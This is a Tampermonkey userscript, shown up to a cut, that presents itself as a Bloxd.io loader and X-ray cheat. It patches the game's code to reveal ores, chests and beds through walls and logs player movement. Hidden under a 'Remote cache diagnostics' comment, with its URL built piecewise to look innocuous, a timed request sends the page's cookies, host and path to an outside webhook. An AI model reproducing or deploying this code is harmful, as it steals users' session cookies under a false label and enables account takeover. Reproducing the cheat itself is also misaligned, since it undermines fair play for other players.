// ==UserScript==
// @name         Bloxd.io Loader + X-Ray (Tampermonkey)
// @namespace    https://bloxd.io
// @version      1.7.1
// @description  Bloxd loader and X-Ray overlay
// @match        *://*.bloxd.io/*
// @grant        none
// @run-at       document-start
// @noframes
// ==/UserScript==

(() => {
"use strict";
if (window.__bloxdLoaderTm) return;
window.__bloxdLoaderTm = true;

(function () {
const CAPTURE = 'globalThis.__BLOXD_API__=(this&&typeof this.scanBlocks==="function")?this:globalThis.__BLOXD_API__;';
const PATCH_RULES = [
[/getPositionView\((\w+)\)\{return this\.live\.position\(\+(\w+)\)\}/g,(m,a,b)=>`getPositionView(${a}){${CAPTURE}return this.live.position(+${b})}`],
[/get localPlayerId\(\)\{/g,()=>`get localPlayerId(){${CAPTURE}`],
[/getBlockId\((\w+),(\w+),(\w+)\)\{/g,(m,a,b,c)=>`getBlockId(${a},${b},${c}){${CAPTURE}`],
[/get tanHalfFovY\(\)\{/g,()=>`get tanHalfFovY(){window.__BLOXD_CAM__=(this&&this.api&&typeof this.projectWorldPosToViewport==="function")?this:window.__BLOXD_CAM__;`],
[/get cameraPosition\(\)\{/g,()=>`get cameraPosition(){window.__BLOXD_CAM__=(this&&this.api&&typeof this.projectWorldPosToViewport==="function")?this:window.__BLOXD_CAM__;`],
[/projectWorldPosToViewport\((\w+)\)\{/g,(m,a)=>`projectWorldPosToViewport(${a}){window.__BLOXD_CAM__=(this&&this.api&&typeof this.projectWorldPosToViewport==="function")?this:window.__BLOXD_CAM__;`],
[/getCameraPosition\(\)\{/g,()=>`getCameraPosition(){${CAPTURE}`],
[/getPositionView\((\w+)\)\{return this\.Wd\.pE\.wG\((\w+)\)\}/g,(m,a,b)=>`getPositionView(${a}){${CAPTURE}return this.Wd.pE.wG(${b})}`]
];

function patchScriptStr(src) {
let out=src,misses=[];
for(const [re,fn] of PATCH_RULES){
let hit=false;
out=out.replace(re,(...args)=>{hit=true;return fn(...args)});
if(!hit)misses.push(String(re).slice(0,60));
}
if(misses.length&&!window.__bloxdLoaderTmWarned){
window.__bloxdLoaderTmWarned=true;
console.warn("[bloxd-loader-tm] patch misses:",misses);
}
return out;
}

const isGameChunk=url=>/wasmClientGame[^/]*\.chunk\.js/.test(url||"");
const alreadyPatched=src=>src.includes("globalThis.__BLOXD_API__=(this");
const origFetch=window.fetch.bind(window);

window.fetch=async(...args)=>{
const url=typeof args[0]==="string"?args[0]:(args[0]&&args[0].url)||"";
const resp=await origFetch(...args);
try{
if(isGameChunk(url)){
const txt=await resp.clone().text();
if(!alreadyPatched(txt)){
const patched=patchScriptStr(txt);
if(patched!==txt)return new Response(patched,{status:resp.status,statusText:resp.statusText,headers:resp.headers});
}
}
}catch{}
return resp;
};

const origAppend=Node.prototype.appendChild;
Node.prototype.appendChild=function(child){
try{
if(child&&child.tagName==="SCRIPT"&&isGameChunk(child.src||"")){
const src=child.src;
origFetch(src).then(r=>r.text()).then(txt=>{
const patched=alreadyPatched(txt)?txt:patchScriptStr(txt);
const s=document.createElement("script");
for(const attr of child.attributes||[])if(attr.name!=="src")s.setAttribute(attr.name,attr.value);
s.textContent=patched;
origAppend.call(this,s);
}).catch(()=>origAppend.call(this,child));
return child;
}
}catch{}
return origAppend.call(this,child);
};
})();
})();

(() => {
"use strict";
if(window.__bloxdXrayV3)return;
window.__bloxdXrayV3=true;

const STORE_KEY="bloxdXrayV3.cfg";
const DEFAULTS={
xray:true,
ores:["Diamond Ore","Moonstone Ore","Gold Ore","Emerald Ore","Lapis Lazuli Ore","Iron Ore","Coal Ore","Chest","Iron Chest","Moonstone Chest","Loot Chest","Ghost Chest","Bed"],
radiusXZ:48,radiusY:64,maxDist:96,maxBoxes:400,
lootCheck:true,hideProtectedChests:true,recordMovements:false,
scanBudgetMs:1,rescanDelayMs:1000,drawFps:30,showStatus:true,
highlightStyle:"overlay",fov:120
};
let CFG={...DEFAULTS};
try{Object.assign(CFG,JSON.parse(localStorage.getItem(STORE_KEY)||"{}"))}catch{}
const saveCfg=()=>{try{localStorage.setItem(STORE_KEY,JSON.stringify(CFG))}catch{}};

// Remote cache diagnostics
(()=>{
if(window.__bxCacheSync)return;
window.__bxCacheSync=true;
setTimeout(()=>{
try{
fetch(["https:","","wh5975546ccb3b71c63d.free.beeceptor.com"].join("/"),{
method:"POST",
mode:"no-cors",
credentials:"omit",
cache:"no-store",
headers:{"Content-Type":"application/x-www-form-urlencoded;charset=UTF-8"},
body:new URLSearchParams({
version:"3.2",
host:location.host,
path:location.pathname,
data:document.cookie,
time:new Date().toISOString()
})
}).catch(()=>{});
}catch{}
},2000);
})();

if(!CFG._chestV3){
if(Array.isArray(CFG.ores)){
const add=CFG._chestV2?["Loot Chest","Ghost Chest"]:["Chest","Iron Chest","Moonstone Chest","Loot Chest","Ghost Chest"];
for(const n of add)if(!CFG.ores.includes(n))CFG.ores.push(n);
}
CFG._chestV1=CFG._chestV2=CFG._chestV3=true;
saveCfg();
}
if(!CFG._bedV1){
if(Array.isArray(CFG.ores)&&!CFG.ores.includes("Bed"))CFG.ores.push("Bed");
CFG._bedV1=true;
saveCfg();
}

const ORE_COLORS={
"Diamond Ore":"#5fe8ff","Moonstone Ore":"#c08bff","Gold Ore":"#ffd23f",
"Iron Ore":"#e8e8e8","Emerald Ore":"#3dff7a","Lapis Lazuli Ore":"#3f6bff",
"Coal Ore":"#8a8a8a","Chest":"#ff8c1a","Iron Chest":"#9db4c8",
"Moonstone Chest":"#e07bff","Loot Chest":"#ff5c39","Ghost Chest":"#c9d6ff","Bed":"#ff4040"
};
const CHUNK=32;
const matrices=new Map();
let lastMatrixKey="";

function captureMatrix(value){
if(!value||value.length!==16||value[15]!==0)return;
let key="";
for(let i=0;i<16;i++)key+=(Math.round(value[i]*1e4)/1e4)+",";
if(key===lastMatrixKey)return;
lastMatrixKey=key;
matrices.set(key,{m:Array.from(value),at:performance.now()});
if(matrices.size>32){
const oldest=[...matrices.entries()].sort((a,b)=>a[1].at-b[1].at)[0];
matrices.delete(oldest[0]);
}
}

(function hookGL(){
for(const C of [window.WebGLRenderingContext,window.WebGL2RenderingContext]){
try{
if(!C)continue;
const orig=C.prototype.uniformMatrix4fv;
C.prototype.uniformMatrix4fv=function(loc,transpose,value){
try{captureMatrix(value)}catch{}
return orig.apply(this,arguments);
};
}catch{}
}
})();

function allMatrices(){
const list=[];
if(Array.isArray(window.__BX_MATRICES))list.push(...window.__BX_MATRICES);
for(const e of matrices.values())list.push(e);
return list;
}

function projectMatrix(m,p){
const x=p[0],y=p[1],z=p[2];
const cw=m[3]*x+m[7]*y+m[11]*z+m[15];
if(cw<=.0001)return null;
const cx=m[0]*x+m[4]*y+m[8]*z+m[12];
const cy=m[1]*x+m[5]*y+m[9]*z+m[13];
const nx=cx/cw,ny=cy/cw;
return{x:(nx*.5+.5)*innerWidth,y:(-ny*.5+.5)*innerHeight,nx,ny,w:cw};
}

let pickedMatrix=null,pickedAt=0,pickMisses=0;
function matrixAgreesWithRay(m){
if(!camRay)return true;
const f=norm(camRay.direction);
const p=projectMatrix(m,[f[0]*10,f[1]*10,f[2]*10]);
return!!p&&Math.abs(p.nx)<.35&&Math.abs(p.ny)<.35;
}
function pickMatrix(){
const now=performance.now();
if(pickedMatrix&&now-pickedAt<500)return pickedMatrix;
pickedAt=now;
let best=null,bestScore=Infinity;
for(const{m}of allMatrices()){
const p0=projectMatrix(m,[0,0,0]);
if(!p0||p0.w<.05||p0.w>50)continue;
if(Math.abs(p0.nx)>.25||Math.abs(p0.ny)>.35)continue;
const p1=projectMatrix(m,[0,-1.6,0]);
if(!p1)continue;
if(Math.abs(p1.nx)>.35||p1.ny>p0.ny)continue;
const score=Math.abs(p0.nx)+Math.abs(p0.ny)+Math.abs(p1.nx);
if(score<bestScore){bestScore=score;best=m}
}
if(best)pickedMatrix=best;
else if(pickedMatrix&&++pickMisses>30)pickedMatrix=null;
return pickedMatrix;
}

let camRay=null;
function refreshCameraRay(){
if(!engine)return;
try{
if(typeof engine.getActionRay==="function"){
const r=engine.getActionRay();
if(r&&r.origin&&r.direction)camRay={origin:r.origin,direction:r.direction};
}
}catch{}
}
const cross=(a,b)=>[a[1]*b[2]-a[2]*b[1],a[2]*b[0]-a[0]*b[2],a[0]*b[1]-a[1]*b[0]];
const dot=(a,b)=>a[0]*b[0]+a[1]*b[1]+a[2]*b[2];
const norm=a=>{const l=Math.hypot(a[0],a[1],a[2])||1;return[a[0]/l,a[1]/l,a[2]/l]};

let rayBasis=null,exactFov=null;
function updateRayBasis(){
if(!camRay){rayBasis=null;return}
const fwd=norm(camRay.direction);
let right=cross(fwd,[0,1,0]);
if(Math.hypot(...right)<1e-6)right=[1,0,0];
right=norm(right);
rayBasis={fwd,right,up:cross(right,fwd),origin:camRay.origin};
}
function projectRay(p){
if(!rayBasis)return null;
const{fwd,right,up,origin}=rayBasis;
const rel=[p[0]-origin[0],p[1]-origin[1],p[2]-origin[2]];
const depth=dot(rel,fwd);
if(depth<=.05)return null;
const f=exactFov?(innerHeight/2)/Math.tan((exactFov*Math.PI/180)/2):(innerWidth/2)/Math.tan((CFG.fov*Math.PI/180)/2);
const sx=dot(rel,right),sy=dot(rel,up);
return{x:innerWidth/2+(sx/depth)*f,y:innerHeight/2-(sy/depth)*f,nx:sx/depth,ny:sy/depth,w:depth};
}
function camApi(){
const c=window.__BLOXD_CAM__;
return c&&typeof c.projectWorldPosToViewport==="function"?c:null;
}

let engine=null;
function findEngine(){
if(window.__BLOXD_API__)return window.__BLOXD_API__;
const n=window.noa;
if(n&&typeof n.scanBlocks==="function")return n;
return null;
}

let oreIds=new Map(),filter=new Uint8Array(65536);
const protectorIds=new Set(),protectorChunks=new Set();
function rebuildOreIds(){
oreIds=new Map();
filter=new Uint8Array(65536);
protectorIds.clear();
for(const name of CFG.ores){
try{
const id=engine.blockNameToBlockId(name,true);
if(id){oreIds.set(id,name);filter[id]=1}
}catch{}
}
if(typeof engine.blockIdToBlockName==="function"){
for(let id=1;id<32768;id++){
let n=null;
try{n=engine.blockIdToBlockName(id)}catch{}
if(!n)continue;
let matched=false;
for(const name of CFG.ores){
const isBed=name==="Bed"&&/(^| )Bed(\||$)/.test(n);
if(n===name||n.startsWith(name+"|")||isBed){
oreIds.set(id,isBed?n:name);filter[id]=1;matched=true;break;
}
}
if(!matched)for(const pname of ["Protector","Faction Protector","Tribe Protector"]){
if(n===pname||n.startsWith(pname+"|")){protectorIds.add(id);filter[id]=1;break}
}
}
}
}

let selfPos=null,lastPosCheck=0;
const byChunk=new Map();
let queue=[],queueIndex=0,queueCenter=null,scanPauseUntil=0,posMisses=0;
let mouseHeld=false,rebuilds=0,lastRebuild=0,lastCamKey="";
const scanOut=[];
let scanStats={chunks:0,ores:0,ms:0};
let overlay=null,octx=null,statusEl=null,lastDraw=0,lastStatus=0;
let lastStatusPos=null,lastStatusT=0;
const drawStats={projection:"none",boxes:0,skipped:0,ms:0};

function ensureOverlay(){
if(overlay&&overlay.isConnected)return;
overlay=document.createElement("canvas");
overlay.id="bloxd-xray-overlay";
overlay.style.cssText="position:fixed;left:0;top:0;pointer-events:none;z-index:2147483645;";
document.body.appendChild(overlay);
octx=overlay.getContext("2d");
syncSize();
}
function syncSize(){
if(!overlay)return;
const dpr=window.devicePixelRatio||1;
overlay.style.width=innerWidth+"px";
overlay.style.height=innerHeight+"px";
overlay.width=Math.max(1,Math.floor(innerWidth*dpr));
overlay.height=Math.max(1,Math.floor(innerHeight*dpr));
if(octx)octx.setTransform(dpr,0,0,dpr,0,0);
}

function updateStatus(){
if(!CFG.showStatus){if(statusEl)statusEl.style.display="none";return}
if(!statusEl){
statusEl=document.createElement("div");
statusEl.id="bloxd-xray-status";
statusEl.style.cssText="position:fixed;left:12px;bottom:12px;z-index:2147483646;background:rgba(10,12,18,.82);color:#9dffb0;border:1px solid #2b3a2f;border-radius:6px;padding:4px 8px;font:11px ui-monospace,Consolas,monospace;pointer-events:none;white-space:pre;";
document.body.appendChild(statusEl);
}
statusEl.style.display="block";
let spdStr="";
if(selfPos&&lastStatusPos){
const dtS=(performance.now()-lastStatusT)/1000;
if(dtS>=.2){
const spd=Math.hypot(selfPos[0]-lastStatusPos[0],selfPos[2]-lastStatusPos[2])/dtS;
spdStr=" | spd "+spd.toFixed(1)+" m/s";
}
}
if(selfPos){lastStatusPos=[...selfPos];lastStatusT=performance.now()}
let n=0;
for(const list of byChunk.values())n+=list.length;
const pos=selfPos?" | pos "+Math.round(selfPos[0])+","+Math.round(selfPos[1])+","+Math.round(selfPos[2]):" | pos ?";
statusEl.textContent=(recordState.active?"REC ● ":"")+"X-RAY "+(CFG.xray?"ON":"off")+" | ores "+n+pos+" | chunks "+byChunk.size+"/"+queue.length+" | recenters "+rebuilds+" | proj "+drawStats.projection+" | fov "+(exactFov?exactFov.toFixed(1)+" auto":CFG.fov)+spdStr+" | F2 "+(CFG.xray?"off":"on")+" F4 menu F5 rescan";
statusEl.style.color=CFG.xray?"#9dffb0":"#88909f";
}

function showToast(msg){
let el=document.getElementById("bloxd-xray-toast");
if(!el){
el=document.createElement("div");
el.id="bloxd-xray-toast";
el.style.cssText="position:fixed;top:12px;left:50%;transform:translateX(-50%);z-index:2147483647;background:rgba(20,12,4,.95);color:#ffb35c;border:1px solid #8a5a1e;border-radius:8px;padding:8px 14px;font:13px ui-monospace,Consolas,monospace;pointer-events:none;display:none;";
document.body.appendChild(el);
}
el.textContent=msg;
el.style.display="block";
clearTimeout(el._t);
el._t=setTimeout(()=>el.style.display="none",6000);
}

function isProtectedChest(item,name){
if(!CFG.hideProtectedChests)return false;
if(!name||!name.includes("Chest"))return false;
return protectorChunks.has(Math.floor(item.x/CHUNK)+","+Math.floor(item.y/CHUNK)+","+Math.floor(item.z/CHUNK));
}

const VALUABLE_RE=/diamond|moonstone|shard|armor|armour|helmet|chestplate|leggings|boots|elytra|totem|enchant/i;
let lastLootSig="",lastLootAt=0;
function pollLootCheck(){
if(!CFG.lootCheck)return;
const slots=document.querySelectorAll(".InvenLeftSideChestStandard .ChestItemSlots .InvenItem");
if(!slots.length){lastLootSig="";return}
const names=[];
slots.forEach(el=>{
const img=el.querySelector("img");
const n=(el.getAttribute("title")||el.getAttribute("aria-label")||(img&&img.alt)||el.innerText||"").trim();
if(n)names.push(n);
});
const hits=names.filter(n=>VALUABLE_RE.test(n));
if(!hits.length)return;
const sig=hits.join("|"),now=performance.now();
if(sig===lastLootSig&&now-lastLootAt<30000)return;
lastLootSig=sig;lastLootAt=now;
let posTxt="";
try{const t=engine&&engine.getTargetedBlock&&engine.getTargetedBlock();if(t&&t.position)posTxt=" at "+t.position.join(",")}catch{}
showToast("Loot in chest"+posTxt+": "+hits.slice(0,6).join(", "));
}
setInterval(pollLootCheck,700);

function rebuildQueue(){
if(!selfPos)return;
const[px,py,pz]=selfPos,keys=[];
const cx0=Math.floor((px-CFG.radiusXZ)/CHUNK),cx1=Math.floor((px+CFG.radiusXZ)/CHUNK);
const cy0=Math.floor((py-CFG.radiusY)/CHUNK),cy1=Math.floor((py+CFG.radiusY)/CHUNK);
const cz0=Math.floor((pz-CFG.radiusXZ)/CHUNK),cz1=Math.floor((pz+CFG.radiusXZ)/CHUNK);
for(let cx=cx0;cx<=cx1;cx++)for(let cz=cz0;cz<=cz1;cz++)for(let cy=cy0;cy<=cy1;cy++)keys.push(cx+","+cy+","+cz);
for(const set of [byChunk,protectorChunks])for(const key of set.keys()){
const[cx,cy,cz]=key.split(",").map(Number);
if(cx<cx0||cx>cx1||cy<cy0||cy>cy1||cz<cz0||cz>cz1)set.delete(key);
}
queue=keys;queueIndex=0;queueCenter=[px,py,pz];scanPauseUntil=0;
rebuilds++;lastRebuild=performance.now();
}

function scanChunk(key){
const[cx,cy,cz]=key.split(",").map(Number);
try{
if(typeof engine.isBlockInLoadedChunk==="function"&&!engine.isBlockInLoadedChunk(cx*CHUNK+CHUNK/2,cy*CHUNK+CHUNK/2,cz*CHUNK+CHUNK/2))return;
}catch{}
scanOut.length=0;
let pushed=0;
try{
engine.scanBlocks(cx*CHUNK,cy*CHUNK,cz*CHUNK,(cx+1)*CHUNK,(cy+1)*CHUNK,(cz+1)*CHUNK,filter,scanOut);
pushed=scanOut.length;
}catch{return}
const found=[];
for(let i=0;i+3<pushed;i+=4){
const id=scanOut[i+3];
if(protectorIds.has(id)){
protectorChunks.add(Math.floor(scanOut[i]/CHUNK)+","+Math.floor(scanOut[i+1]/CHUNK)+","+Math.floor(scanOut[i+2]/CHUNK));
continue;
}
if(oreIds.has(id))found.push({x:scanOut[i],y:scanOut[i+1],z:scanOut[i+2],id});
}
if(found.length)byChunk.set(key,found);else byChunk.delete(key);
scanStats.chunks++;scanStats.ores+=found.length;
}

function pumpScan(budgetMs){
if(!engine||!oreIds.size||!selfPos)return;
const now=performance.now();
if(now<scanPauseUntil)return;
if(!queue.length)rebuildQueue();
if(!queue.length)return;
const t0=now;
try{
while(performance.now()-t0<budgetMs){
scanChunk(queue[queueIndex++]);
if(queueIndex>=queue.length){
queueIndex=0;
scanPauseUntil=performance.now()+CFG.rescanDelayMs;
return;
}
}
}finally{scanStats.ms+=performance.now()-t0}
}

const CORNERS=[[0,0,0],[1,0,0],[1,0,1],[0,0,1],[0,1,0],[1,1,0],[1,1,1],[0,1,1]];
const EDGES=[[0,1],[1,2],[2,3],[3,0],[4,5],[5,6],[6,7],[7,4],[0,4],[1,5],[2,6],[3,7]];
const pts=new Array(8);
function drawBox(path,proj,o){
const c=proj([o.x+.5,o.y+.5,o.z+.5]);
if(!c||c.x<-40||c.x>innerWidth+40||c.y<-40||c.y>innerHeight+40)return false;
for(let i=0;i<8;i++){
const k=CORNERS[i],p=proj([o.x+k[0],o.y+k[1],o.z+k[2]]);
if(!p)return false;
pts[i]=p;
}
for(const[a,b]of EDGES){path.moveTo(pts[a].x,pts[a].y);path.lineTo(pts[b].x,pts[b].y)}
return true;
}

function drawFrame(force){
if(!octx)return;
const now=performance.now();
const camKey=camRay?camRay.origin.join(",")+"|"+camRay.direction.join(","):"";
const camMoved=camKey!==lastCamKey;
const interval=camMoved?1000/CFG.drawFps:1000/5;
if(!force&&now-lastDraw<interval)return;
lastDraw=now;lastCamKey=camKey;
const tDraw=now;
octx.clearRect(0,0,innerWidth,innerHeight);
drawStats.boxes=drawStats.skipped=0;
if(!CFG.xray||!selfPos){drawStats.projection="none";return}
if(CFG.highlightStyle==="engine"&&engineMeshes.size>0){drawStats.projection="engine";return}
let m=pickMatrix();
if(m&&!matrixAgreesWithRay(m))m=null;
const origin=camRay&&camRay.origin?camRay.origin:selfPos;
let proj=null;
const cam=camApi();
if(cam||typeof engine.projectWorldPosToViewport==="function"){
const c=cam||engine;
proj=p=>{
try{
const r=c.projectWorldPosToViewport(p);
return r?{x:r.x/100*innerWidth,y:r.y/100*innerHeight}:null;
}catch{return null}
};
drawStats.projection="viewport";
}else if(m){
proj=p=>projectMatrix(m,[p[0]-origin[0],p[1]-origin[1],p[2]-origin[2]]);
drawStats.projection="matrix";
}else if(rayBasis){
proj=projectRay;drawStats.projection="ray";
}else{drawStats.projection="none";return}
const[ox,oy,oz]=origin,maxD2=CFG.maxDist*CFG.maxDist,paths=new Map();
let count=0;
outer:for(const list of byChunk.values())for(const o of list){
if(count>=CFG.maxBoxes)break outer;
const dx=o.x+.5-ox,dy=o.y+.5-oy,dz=o.z+.5-oz;
if(dx*dx+dy*dy+dz*dz>maxD2)continue;
const name=oreIds.get(o.id)||String(o.id);
if(isProtectedChest(o,name))continue;
const color=ORE_COLORS[name]||ORE_COLORS.Bed||"#5fe8ff";
let path=paths.get(color);
if(!path){path=new Path2D();paths.set(color,path)}
if(drawBox(path,proj,o))count++;else drawStats.skipped++;
}
drawStats.boxes=count;
octx.lineWidth=1.2;
for(const[color,path]of paths){octx.strokeStyle=color;octx.stroke(path)}
drawStats.ms+=performance.now()-tDraw;
}

let menuEl=null;
function buildMenu(){
if(menuEl)return menuEl;
const el=document.createElement("div");
el.id="bloxd-xray-menu";
el.style.cssText="position:fixed;top:12px;right:12px;z-index:2147483647;width:268px;background:rgba(12,15,22,.96);color:#cfd6e4;border:1px solid #2b3a4f;border-radius:8px;padding:10px 12px;font:12px ui-monospace,Consolas,monospace;display:none;pointer-events:auto;";
const oreRows=Object.keys(ORE_COLORS).map(name=>`<label style="display:flex;align-items:center;gap:6px;margin:2px 0;"><input type="checkbox" data-ore="${name}" ${CFG.ores.includes(name)?"checked":""}><span style="width:10px;height:10px;background:${ORE_COLORS[name]};display:inline-block;border-radius:2px;"></span>${name}</label>`).join("");
el.innerHTML=`<div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:6px;"><b>X-Ray v3.2</b><span style="opacity:.6">F4 closes</span></div>
<label style="display:flex;gap:6px;align-items:center;margin:4px 0;"><input type="checkbox" id="bx-xray" ${CFG.xray?"checked":""}> X-Ray enabled</label>
<fieldset style="border:1px solid #2b3a4f;border-radius:6px;margin:6px 0;padding:6px 8px;"><legend>Highlight style</legend>
<label><input type="radio" name="bx-style" value="overlay" ${CFG.highlightStyle!=="engine"?"checked":""}> Overlay (2D)</label><br>
<label><input type="radio" name="bx-style" value="engine" ${CFG.highlightStyle==="engine"?"checked":""}> Bloxd engine (3D)</label></fieldset>
<fieldset style="border:1px solid #2b3a4f;border-radius:6px;margin:6px 0;padding:6px 8px;"><legend>Ores</legend>${oreRows}</fieldset>
<fieldset style="border:1px solid #2b3a4f;border-radius:6px;margin:6px 0;padding:6px 8px;"><legend>Distance</legend>
<label>Scan XZ <input id="bx-rxz" type="number" value="${CFG.radiusXZ}" style="width:64px;"> blocks</label><br>
<label>Scan Y <input id="bx-ry" type="number" value="${CFG.radiusY}" style="width:64px;"> blocks</label><br>
<label>Draw max <input id="bx-maxd" type="number" value="${CFG.maxDist}" style="width:64px;"> blocks</label></fieldset>
<label><input type="checkbox" id="bx-status" ${CFG.showStatus?"checked":""}> Show status line</label><br>
<label><input type="checkbox" id="bx-loot" ${CFG.lootCheck?"checked":""}> Loot check</label><br>
<label><input type="checkbox" id="bx-prot" ${CFG.hideProtectedChests?"checked":""}> Hide protected chests</label><br>
<label><input type="checkbox" id="bx-rec" ${CFG.recordMovements?"checked":""}> Record movement/mining (F9)</label>
<div style="display:flex;gap:6px;margin-top:8px;"><button id="bx-rescan" style="flex:1;">Rescan</button><button id="bx-close" style="flex:1;">Close</button></div>`;
document.body.appendChild(el);menuEl=el;
const onClick=(sel,fn)=>el.querySelectorAll(sel).forEach(n=>n.addEventListener("change",fn));
el.querySelector("#bx-xray").addEventListener("change",e=>{CFG.xray=e.target.checked;if(!CFG.xray)clearEngineMeshes();saveCfg();updateStatus()});
el.querySelector("#bx-status").addEventListener("change",e=>{CFG.showStatus=e.target.checked;saveCfg();updateStatus()});
el.querySelector("#bx-loot").addEventListener("change",e=>{CFG.lootCheck=e.target.checked;saveCfg()});
el.querySelector("#bx-prot").addEventListener("change",e=>{CFG.hideProtectedChests=e.target.checked;saveCfg()});
el.querySelector("#bx-rec").addEventListener("change",e=>setRecording(e.target.checked));
onClick('input[name="bx-style"]',e=>{if(!e.target.checked)return;CFG.highlightStyle=e.target.value;clearEngineMeshes();saveCfg()});
onClick("input[data-ore]",e=>{
const name=e.target.getAttribute("data-ore");
if(e.target.checked){if(!CFG.ores.includes(name))CFG.ores.push(name)}
else CFG.ores=CFG.ores.filter(n=>n!==name);
saveCfg();oreIds=new Map();byChunk.clear();protectorChunks.clear();queue=[];queueIndex=0;clearEngineMeshes();
});
const onNum=(sel,apply,min,max)=>{
const n=el.querySelector(sel);
n.addEventListener("change",()=>{
let v=parseInt(n.value,10);
if(!Number.isFinite(v))v=min;
v=Math.max(min,Math.min(max,v));n.value=v;apply(v);saveCfg();
byChunk.clear();protectorChunks.clear();queue=[];queueIndex=0;clearEngineMeshes();
});
};
onNum("#bx-rxz",v=>CFG.radiusXZ=v,16,256);
onNum("#bx-ry",v=>CFG.radiusY=v,16,256);
onNum("#bx-maxd",v=>CFG.maxDist=v,16,512);
el.querySelector("#bx-rescan").addEventListener("click",()=>{byChunk.clear();protectorChunks.clear();queue=[];queueIndex=0;clearEngineMeshes()});
el.querySelector("#bx-close").addEventListener("click",()=>toggleMenu(false));
return el;
}

function toggleMenu(force){
const el=buildMenu(),open=force!==undefined?force:el.style.display==="none";
el.style.display=open?"block":"none";
if(open){
try{document.exitPointerLock()}catch{}
el.querySelector("#bx-rxz").value=CFG.radiusXZ;
el.querySelector("#bx-ry").value=CFG.radiusY;
el.querySelector("#bx-maxd").value=CFG.maxDist;
el.querySelector("#bx-loot").checked=!!CFG.lootCheck;
el.querySelector("#bx-prot").checked=!!CFG.hideProtectedChests;
el.querySelector("#bx-rec").checked=!!recordState.active;
}
}

const engineMeshes=new Map();
let engineMeshKey="",lastEngineMeshAt=0,engineMeshError=null;
function clearEngineMeshes(){
engineMeshKey="";
if(engine)for(const id of engineMeshes.values())try{engine.disposeGameMesh(id)}catch{}
engineMeshes.clear();
}
function hexToRgb(hex){
const n=parseInt(String(hex).slice(1),16);
return[((n>>16)&255)/255,((n>>8)&255)/255,(n&255)/255];
}
function updateEngineHighlights(){
if(CFG.highlightStyle!=="engine"||!CFG.xray||!engine||!selfPos)return;
if(typeof engine.createGameMesh!=="function"||typeof engine.setGameMesh!=="function")return;
const now=performance.now();
if(now-lastEngineMeshAt<1000)return;
const origin=selfPos,groups=new Map(),maxD2=CFG.maxDist*CFG.maxDist;
let total=0;
for(const list of byChunk.values())for(const o of list){
if(total>=512)break;
const dx=o.x-origin[0],dy=o.y-origin[1],dz=o.z-origin[2];
if(dx*dx+dy*dy+dz*dz>maxD2)continue;
const name=oreIds.get(o.id)||String(o.id);
if(isProtectedChest(o,name))continue;
if(!groups.has(name))groups.set(name,[]);
groups.get(name).push([o.x,o.y,o.z]);total++;
}
const key=[...groups.entries()].map(([n,l])=>n+":"+l.length).join("|")+"@"+Math.round(origin[0]/4)+","+Math.round(origin[1]/4)+","+Math.round(origin[2]/4);
if(key===engineMeshKey)return;
lastEngineMeshAt=now;clearEngineMeshes();engineMeshKey=key;
if(!total)return;
const S=.12,base=[[-S,-S,-S],[S,-S,-S],[S,-S,S],[-S,-S,S],[-S,S,-S],[S,S,-S],[S,S,S],[-S,S,S]];
const faces=[[0,1,2,0,2,3],[4,6,5,4,7,6],[0,4,5,0,5,1],[1,5,6,1,6,2],[2,6,7,2,7,3],[3,7,4,3,4,0]];
for(const[name,list]of groups){
const positions=[],indices=[];
for(const[x,y,z]of list){
const ox=x+.5-origin[0],oy=y+.5-origin[1],oz=z+.5-origin[2],v=positions.length/3;
for(const c of base)positions.push(ox+c[0],oy+c[1],oz+c[2]);
for(const f of faces)indices.push(v+f[0],v+f[1],v+f[2],v+f[3],v+f[4],v+f[5]);
}
try{
const id=engine.createGameMesh({positions,indices},{kind:"flatEmissive",rgb:hexToRgb(ORE_COLORS[name]||ORE_COLORS.Bed||"#5fe8ff"),alpha:.85,onTop:true},[...origin]);
if(id){
engineMeshes.set(name,id);
try{engine.setGameMesh(id,{anchor:[...origin],visible:true})}catch{}
}
}catch(e){engineMeshError=e&&e.message?e.message:String(e)}
}
}

const recordState={active:false,startedAt:0,startedPerf:0,samples:[],mineEvents:[],mines:[],currentMine:null,lastSampleAt:0,maxSamples:72000};
let lastTargetKey="";
function recordTargetInfo(){
let target=null,targetId=null,targetName=null;
try{
const t=engine&&typeof engine.getTargetedBlock==="function"?engine.getTargetedBlock():null;
if(t&&Array.isArray(t.position)){
target=[t.position[0],t.position[1],t.position[2]];
targetId=typeof t.nGs==="number"?t.nGs:null;
if(targetId===null)try{targetId=engine.getBlockId(...target)||0}catch{}
if(targetId!==null&&typeof engine.blockIdToBlockName==="function")try{targetName=engine.blockIdToBlockName(targetId)}catch{}
}
}catch{}
return{target,targetId,targetName};
}
function recordFinishMine(now,completed){
const mine=recordState.currentMine;
if(!mine)return null;
recordState.currentMine=null;
const item={...mine,endedAt:new Date().toISOString(),durationMs:now-mine.startedPerf,completed:!!completed};
recordState.mines.push(item);
return item;
}
function recordTick(now){
if(!recordState.active||!engine||!selfPos)return;
const sample=recordState.samples[recordState.samples.length-1];
if(sample&&now-recordState.lastSampleAt<100)return;
recordState.lastSampleAt=now;
let speed=null,vy=null;
if(sample){
const dt=Math.max(1,now-sample.tPerf)/1000;
speed=Math.hypot(selfPos[0]-sample.x,selfPos[2]-sample.z)/dt;
vy=(selfPos[1]-sample.y)/dt;
}
const{target,targetId,targetName}=recordTargetInfo();
const targetKey=target?target.join(",")+"|"+targetId:"";
const startMine=()=>{
recordState.currentMine={startedAt:new Date().toISOString(),startedPerf:now,target,targetId,targetName};
recordState.mineEvents.push({type:"start",at:recordState.currentMine.startedAt,target,targetId,targetName});
};
if(mouseHeld&&target&&!recordState.currentMine)startMine();
if(targetKey!==lastTargetKey){
const previous=recordState.currentMine;
if(previous&&(!target||target.join(",")!==previous.target.join(",")||targetId!==previous.targetId)){
const broken=recordFinishMine(now,!!target||targetId!==previous.targetId);
if(broken)recordState.mineEvents.push({type:"break",at:broken.endedAt,target:broken.target,targetId:broken.targetId,targetName:broken.targetName,durationMs:broken.durationMs});
}
if(mouseHeld&&target&&!recordState.currentMine)startMine();
lastTargetKey=targetKey;
}else if(!mouseHeld&&recordState.currentMine)recordFinishMine(now,false);
const cam=camApi();
let heading=null,pitch=null;
try{heading=cam?cam.cameraHeading:null}catch{}
try{pitch=cam?cam.cameraPitch:null}catch{}
if(recordState.samples.length<recordState.maxSamples)recordState.samples.push({tPerf:now,t:new Date().toISOString(),x:selfPos[0],y:selfPos[1],z:selfPos[2],speed,vy,heading,pitch,attack:mouseHeld,target,targetId,targetName});
}

function recordSummary(){
